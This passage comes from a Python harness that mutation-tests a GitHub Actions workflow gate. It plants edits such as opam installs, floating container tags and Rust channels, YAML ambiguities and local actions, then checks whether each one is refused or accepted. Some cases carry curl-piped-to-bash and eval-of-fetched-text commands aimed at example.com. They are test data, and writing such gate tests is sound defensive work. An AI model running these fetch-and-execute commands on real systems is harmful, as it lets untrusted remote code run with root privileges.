     add(ZZ, f"name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: {SOE}\n"),
     r"SOE-CALL: .*job `p` calls setup-ocaml-env as a job-level"),
    (R, "N06 opam via `bash -c` string (round 4)",
     add(ZZ, wf("      - run: bash -c 'sudo apt-get install -y opam'\n")),
     r"OPAM-ELSEWHERE: .*a `apt-get` command names opam"),
    (R, "N07 apt operands from stdin via xargs (round 4)",
     add(ZZ, wf("      - run: echo opam | xargs sudo apt-get install -y\n")),
     r"PM-UNRESOLVED-OPERAND: .*`apt-get` under xargs"),
    (R, "N08 a literal assignment re-bound by a for loop (round 4)",
     add(ZZ, wf("      - run: |\n          P=jq\n          for P in opam; do sudo apt-get install -y $P; done\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `apt-get` command"),
    (R, "N09 apt operand from a command substitution (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y \"$(echo opam)\"\n")),
     r"PM-UNRESOLVED-OPERAND: .*in a `apt-get` command is an expansion"),
    (R, "N10 apt glob operand (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y 'op?m'\n")),
     r"PM-UNRESOLVED-OPERAND: .*`op\?m` in a `apt-get` command"),
    (R, "N11 apt regex operand (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y op.m\n")),
     r"PM-UNRESOLVED-OPERAND: .*apt operand `op\.m` is not a plain package name"),
    (R, "N12 `python3 -m pip install opam` (round 4)",
     add(ZZ, wf("      - run: python3 -m pip install opam\n")),
     r"OPAM-ELSEWHERE: .*a `pip` command names opam"),
    (R, "N13 curl | sudo -E bash (round 4)",
     add(ZZ, wf("      - run: curl -fsSL https://example.com/i.sh | sudo -E bash\n")),
     r"FETCH-EXEC: .*pipes fetched text into `bash`"),
    (R, "N14 curl | tee | sh (round 4)",
     add(ZZ, wf("      - run: curl -fsSL https://example.com/i.sh | tee /tmp/i | sh\n")),
     r"FETCH-EXEC: .*pipes fetched text into `sh`"),
    (R, "N15 eval \"$(curl ...)\" (round 4)",
     add(ZZ, wf("      - run: eval \"$(curl -fsSL https://example.com/env)\"\n")),
     r"FETCH-EXEC: .*runs fetched text as a program"),
    (A, "N16 curl | python3 -c (stdin is data, not the program) (round 4)",
     add(ZZ, wf("      - run: curl -fsS https://api.github.com/x | python3 -c 'import sys,json; print(json.load(sys.stdin))'\n")),
     None),
    (R, "N17 curl -o /usr/local/bin/opam from anywhere (round 4)",
     add(ZZ, wf("      - run: sudo curl -fsSL -o /usr/local/bin/opam https://example.com/o\n")),
     r"OPAM-ELSEWHERE: .*writes a file named opam with `curl`"),
    (R, "N18 an opam release binary from a mirror (round 4)",
     add(ZZ, wf("      - run: curl -fsSLo /tmp/o https://mirror.example/opam-2.1.6-x86_64-linux\n")),
     r"OPAM-ELSEWHERE: .*fetches opam outside"),
    (A, "N19 cloning opam-repository is not installing opam (round 4)",
     add(ZZ, wf("      - run: git clone --depth 1 https://github.com/ocaml/opam-repository /tmp/r\n")),
     None),
    (R, "N20 docker pull of a locally built tag (a pull fetches from a registry) (round 4)",
     add(ZZ, wf("      - run: docker build -t local:ci .\n      - run: docker pull local:ci\n")),
     r"FLOATING-IMAGE: .*`docker pull` of `local:ci` \(not a digest \(a pull always fetches"),
    (R, "N21 docker run with an option outside the flag table (round 4)",
     add(ZZ, wf(f"      - run: docker run --frobnicate x ocaml/opam@sha256:{D64} true\n")),
     r"FLOATING-IMAGE: .*option `--frobnicate` is not in this gate's flag table"),
    (R, "N22 docker global option before the subcommand (round 4)",
     add(ZZ, wf("      - run: docker --context other run ocaml/opam:latest true\n")),
     r"FLOATING-IMAGE: .*global options before the subcommand"),
    (R, "N23 docker $IMG re-assigned in the run block (round 4)",
     add(ZZ, wf("      - run: |\n          IMG=ocaml/opam:latest\n          docker run --rm \"$IMG\" true\n",
                pre=f"env:\n  IMG: ocaml/opam@sha256:{D64}\n")),
     r"FLOATING-IMAGE: .*`IMG` is assigned in this run block"),
    (R, "N23b docker $IMG re-bound by `read` in the run block (round 4)",
      add(ZZ, wf("      - run: |\n          read IMG < /tmp/img\n          docker run --rm \"$IMG\" true\n",
                 jextra=f"    env:\n      IMG: ocaml/opam@sha256:{D64}\n")),
     r"FLOATING-IMAGE: .*`IMG` is assigned in this run block"),
    (A, "N24 docker $IMG from a digest in job env (round 4)",
     add(ZZ, wf("      - run: docker run --rm \"$IMG\" true\n", jextra=f"    env:\n      IMG: ocaml/opam@sha256:{D64}\n")),
     None),
    (R, "N25 podman run by tag (round 4)",
     add(ZZ, wf("      - run: podman run --rm ocaml/opam:latest true\n")),
     r"FLOATING-IMAGE: .*`podman run` of `ocaml/opam:latest`"),
    (R, "N26 docker run with -it cluster then a tag (round 4)",
     add(ZZ, wf("      - run: docker run -it -e X=1 --name n ocaml/opam:5.1 true\n")),
     r"FLOATING-IMAGE: .*`docker run` of `ocaml/opam:5\.1`"),
    (R, "N27 container from a matrix of tags (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra="    strategy:\n      matrix:\n        img: [ocaml/opam:5.1]\n    container: ${{ matrix.img }}\n")),
     r"FLOATING-IMAGE: .*container `ocaml/opam:5\.1` is not pinned"),
    (A, "N28 container from a matrix of digests (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra=f"    strategy:\n      matrix:\n        img: [ocaml/opam@sha256:{D64}]\n    container: ${{{{ matrix.img }}}}\n")),
     None),
    (R, "N29 RUSTUP_TOOLCHAIN: stable in job env (round 4)",
     add(ZZ, wf("      - run: cargo build\n", jextra="    env:\n      RUSTUP_TOOLCHAIN: stable\n")),
     r"FLOATING-TOOLCHAIN: .*env RUSTUP_TOOLCHAIN `stable`"),
    (R, "N30 RUSTUP_TOOLCHAIN=nightly in run text (round 4)",
     add(ZZ, wf("      - run: RUSTUP_TOOLCHAIN=nightly cargo build\n")),
     r"FLOATING-TOOLCHAIN: .*`RUSTUP_TOOLCHAIN=nightly` is not an exact toolchain"),
    (R, "N31 rust-toolchain.toml with channel stable (round 4)",
     add("rust-toolchain.toml", "[toolchain]\nchannel = \"stable\"\n"),
     r"FLOATING-TOOLCHAIN: rust-toolchain\.toml selects rust channel `stable`"),
    (A, "N32 rust-toolchain.toml with an exact channel (round 4)",
     add("rust-toolchain.toml", "[toolchain]\nchannel = \"1.99.1\"\n"),
     None),
    (R, "N33 cargo +1.99 (a minor floats) (round 4)",
     add(ZZ, wf("      - run: cargo +1.99 build\n")),
     r"`cargo \+1\.99` selects a toolchain that is not an exact"),
    (A, "N34 rustup component add with an exact toolchain (round 4)",
     add(ZZ, wf("      - run: rustup component add clippy --toolchain 1.99.1\n")),
     None),
    (R, "N35 duplicate `run` key hides the first value from safe_load (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y opam\n        run: echo ok\n")),
     r"YAML-AMBIGUOUS: .*zz\.yml line \d+: duplicate key `run`"),
    (R, "N36 a Unicode line separator (YAML 1.1 and 1.2 disagree) (round 4)",
     add(ZZ, wf("      - run: echo hi # x\u2028      - run: echo there\n")),
     r"YAML-AMBIGUOUS: .*zz\.yml contains a NEL, LS, PS or bare CR"),
    (R, "N37 a `<<` merge key without an anchor (round 4)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  planted:\n    <<: {runs-on: ubuntu-latest}\n    steps:\n      - run: echo\n"),
     r"YAML-ALIAS: .*zz\.yml line \d+: a `<<` merge key"),
    (R, "N38 a job id YAML 1.1 reads as a boolean (round 4)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  yes:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     r"YAML-AMBIGUOUS: .*key `yes` is read by YAML 1\.1 as a bool"),
    (R, "N39 a newly registered repo that nothing classifies (round 4)",
     reg("evil/toolchain", "3" * 40, "v1.0.0"),
     r"UNCLASSIFIED-ACTION: evil/toolchain is registered"),
    (R, "N40 a node (JavaScript) local action (round 4)",
     add(".github/actions/n/action.yml", "name: n\nruns:\n  using: node20\n  main: index.js\n"),
     r"LOCAL-ACTION: \.github/actions/n/action\.yml has runs\.using `node20`"),
    (R, "N41 a directory with both action.yml and action.yaml (round 4)",
     multi(add(".github/actions/b/action.yml", "name: b\nruns:\n  using: composite\n  steps: []\n"),
           add(".github/actions/b/action.yaml", "name: b\nruns:\n  using: composite\n  steps: []\n")),
     r"LOCAL-ACTION: \.github/actions/b holds both"),
    (R, "N42 a local action that does not exist (round 4)",
     add(ZZ, wf("      - uses: ./.github/actions/missing\n")),
     r"LOCAL-ACTION: .*`\./\.github/actions/missing` \(line \d+\): no action\.yml/action\.yaml"),
    (R, "N43 a job-level local workflow that does not exist (round 4)",
     add(ZZ, "name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: ./.github/workflows/nope.yml\n"),
     r"LOCAL-ACTION: .*job `p` calls `\./\.github/workflows/nope\.yml`"),
    (R, "N44 a local reference with an @ref (round 4)",
     add(ZZ, wf("      - uses: ./.github/actions/setup-ocaml-env@v1\n")),
     r"LOCAL-ACTION: .*a local reference cannot carry an `@ref`"),
    (R, "N45 text after the version comment (round 4)",
     add(ZZ, wf(f"      - uses: {CO} trailing\n")),
     r"UNSCANNED-USES: .*is followed by `# v4\.4\.0 trailing`"),
    (R, "N46 a `uses` key that is not a step's (round 4)",
     add(ZZ, wf(f"      - uses: {GS}\n        with:\n          uses: ocaml/setup-ocaml@v3\n          script: x\n")),
     r"UNSCANNED-USES: .*a `uses` key that is not a step's or a job's \(`ocaml/setup-ocaml@v3`\)"),
    (R, "N47 a new composite with shell: sh (round 4)",
     add(".github/actions/s/action.yml", "name: s\nruns:\n  using: composite\n  steps:\n    - name: x\n      shell: sh\n      run: echo\n"),
     r"SHELL: \.github/actions/s/action\.yml step `x` shell is `sh`"),
    (R, "N48 job-level defaults.run.shell (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra="    defaults:\n      run:\n        shell: bash -e {0}\n")),
     r"SHELL: .*job `planted` defaults\.run\.shell is `bash -e \{0\}`"),
    (R, "N49 opam-devel through opam-packages (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          opam-packages: opam-devel\n")),
     r"SOE-CALL: .*input `opam-packages` has words \['opam-devel'\]"),
    (R, "N50 SOE input as an expression (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          system-packages: ${{{{ inputs.pkgs }}}}\n")),
     r"SOE-CALL: .*input `system-packages` is not a literal string"),
    (R, "N51 a variable assigned from a `${{ }}` expression (round 4)",
     add(ZZ, wf("      - run: |\n          P=${{ inputs.pkgs }}\n          pip install $P\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `pip` command"),
    (R, "N52 a glob inside a resolved variable value (round 4)",
     add(ZZ, wf("      - run: |\n          P='op*'\n          conda install $P\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `conda` command"),
    (R, "N53 a composite step deleted (reported as such, not only as a floor) (round 4)",
     sub(COMPOSITE, ("    - name: Pin the local opam packages\n      shell: bash\n      run: |\n"
                     "        set -euo pipefail\n        for f in ./*.opam; do\n"
                     "          opam pin --no-action add \"$(basename \"$f\" .opam).dev\" .\n"
                     "        done\n        opam config report\n", "")),
     r"COMPOSITE-NOT-CANONICAL: .* has 8 steps; CANON_COMPOSITE has 9"),
]


def apply_edit(root: Path, edit) -> str | None:
    """Apply one planted edit; return a ROT message if an anchor is missing."""
    kind, name, payload = edit
    if kind == "multi":
        for e in payload:
            err = apply_edit(root, e)
            if err:
                return err
        return None
    if kind == "add":
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(payload)
        return None
    if kind == "link":
        os.symlink(payload, root / name)
        return None
    if kind == "reg":
        f = root / REGISTRY
        d = json.loads(f.read_text())
        sha, ver = payload
        d.setdefault(name, {})[sha] = ver
        f.write_text(json.dumps(d, indent=2) + "\n")
        return None
    f = root / name
    t = f.read_text()
    for old, new in payload:
        if t.count(old) != 1:
            return f"anchor occurs {t.count(old)} times in {name}"
        t = t.replace(old, new)
    f.write_text(t)
    return None


def load_gate(gate: Path):
    spec = importlib.util.spec_from_file_location(f"_wt_gate_{abs(hash(str(gate)))}", gate)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def make_runner(gate: Path, force_subprocess: bool):
    mod = None
    if not force_subprocess:
        # A gate that cannot even be imported fails here, loudly; an older
        # gate whose main() takes no argv is run as a subprocess instead.
        mod = load_gate(gate)
        if not inspect.signature(mod.main).parameters:
            mod = None

    if mod is None:
        def run(root: Path) -> tuple[int, str]:
            p = subprocess.run([sys.executable, str(gate), "--repo", str(root)],
                               capture_output=True, text=True)
            return p.returncode, p.stdout + p.stderr
        return run, "subprocess"

    def run(root: Path) -> tuple[int, str]:
        # A gate that CRASHES is not caught: the traceback ends the whole
        # run with a non-zero exit, which is the honest outcome.
        buf = io.StringIO()
        try:
            with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
                rc = mod.main(["--repo", str(root)])
        except SystemExit as exc:   # argparse errors exit 2
            rc = exc.code if isinstance(exc.code, int) else 2
        return rc, buf.getvalue()
    return run, "in-process"


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--gate", default=str(REPO / "scripts/tools/check_workflow_triggers.py"))
    ap.add_argument("--subprocess", action="store_true",
                    help="run the gate as a subprocess even if it can run in-process")
    ns = ap.parse_args()
    gate = Path(ns.gate).resolve()
    run_gate, how = make_runner(gate, ns.subprocess)
    bad = 0
    print(f"[wt-killtests] gate {gate} ({how}); {len(CASES)} case(s)")
    with tempfile.TemporaryDirectory() as td:
        base = Path(td) / "base"
        shutil.copytree(REPO / ".github", base / ".github", symlinks=True)
        rc, out = run_gate(base)
        if rc != 0:
            print(f"[wt-killtests] FAIL: the unmutated tree does not PASS (rc={rc}); "
                  f"every result below would be vacuous\n{out}")
            return 1
        for i, (want, label, edit, rx) in enumerate(CASES):
            root = Path(td) / f"c{i}"
            shutil.copytree(base, root, symlinks=True)
            err = apply_edit(root, edit)
            if err:
                print(f"[wt-killtests] ROT: case '{label}': {err}")
                bad += 1
                continue
            rc, out = run_gate(root)
            if want == R:
                rxs = (rx,) if isinstance(rx, str) else rx
                missing = [x for x in rxs if re.search(x, out, re.S) is None]
                ok = rc == 1 and not missing
            else:
                missing = []
                ok = rc == 0
            print(f"[wt-killtests] {'ok  ' if ok else 'FAIL'} {want} {label} (rc={rc})")
            if not ok:
                bad += 1
                for x in missing:
                    print(f"    missing finding: {x}")
                print("    " + out.strip().replace("\n", "\n    ")[:2000])
            shutil.rmtree(root, ignore_errors=True)
    n = len(CASES)
    if bad:
        print(f"[wt-killtests] FAIL: {bad} of {n} case(s) had the wrong outcome")
        return 1
    print(f"[wt-killtests] PASS: {n} case(s) "
          f"({sum(c[0] == R for c in CASES)} refused, {sum(c[0] == A for c in CASES)} "
          f"accepted) against a clean tree that passes")
    return 0


if __name__ == "__main__":
    sys.exit(main())
